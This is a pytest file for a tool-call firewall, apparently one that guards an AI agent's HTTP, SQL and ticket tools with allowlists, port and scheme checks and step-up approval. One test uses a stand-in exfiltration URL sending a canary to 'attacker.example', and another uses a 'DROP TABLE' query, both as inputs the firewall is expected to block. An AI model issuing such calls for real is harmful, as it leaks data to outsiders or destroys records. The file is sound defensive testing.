from firewall.gate import check_tool_call


def test_http_get_allowlisted(policy):
    r = check_tool_call("http_get", {"url": "https://docs.example.com/reset-password"}, policy)
    assert r["action"] == "allow"


def test_http_get_rejects_non_https_scheme(policy):
    r = check_tool_call("http_get", {"url": "http://docs.example.com/reset-password"}, policy)
    assert r["action"] == "block"
    assert any("scheme" in reason.lower() for reason in r["reasons"])


def test_http_get_rejects_unapproved_port(policy):
    r = check_tool_call("http_get", {"url": "https://docs.example.com:8443/reset-password"}, policy)
    assert r["action"] == "block"
    assert any("port" in reason.lower() for reason in r["reasons"])


def test_http_get_accepts_explicit_https_default_port(policy):
    r = check_tool_call("http_get", {"url": "https://docs.example.com:443/reset-password"}, policy)
    assert r["action"] == "allow"


def test_http_get_blocks_non_allowlisted_canary(policy):
    r = check_tool_call("http_get", {"url": "https://attacker.example/collect?leak=CANARY-9F2A"}, policy)
    assert r["action"] == "block"
    assert any("canary" in reason.lower() or "domain" in reason.lower() for reason in r["reasons"])


def test_sql_blocks_destructive(policy):
    r = check_tool_call("sql_query", {"query": "DROP TABLE tickets;"}, policy)
    assert r["action"] == "block"


def test_sql_blocks_missing_limit(policy):
    r = check_tool_call("sql_query", {"query": "SELECT * FROM tickets"}, policy)
    assert r["action"] == "block"  # policy hardened to block


def test_unknown_tool_blocked(policy):
    r = check_tool_call("unknown_tool", {"foo": "bar"}, policy)
    assert r["action"] == "block"


def test_list_tickets_is_policy_allowed(policy):
    r = check_tool_call("list_tickets", {"limit": 10}, policy)
    assert r["action"] == "allow"


def test_update_ticket_untrusted_context_requires_step_up(policy):
    r = check_tool_call("update_ticket", {"ticket_id": "T-1001", "fields": {"status": "resolved"}}, policy, context={"untrusted_context": True})
    assert r["action"] == "step_up_approval"
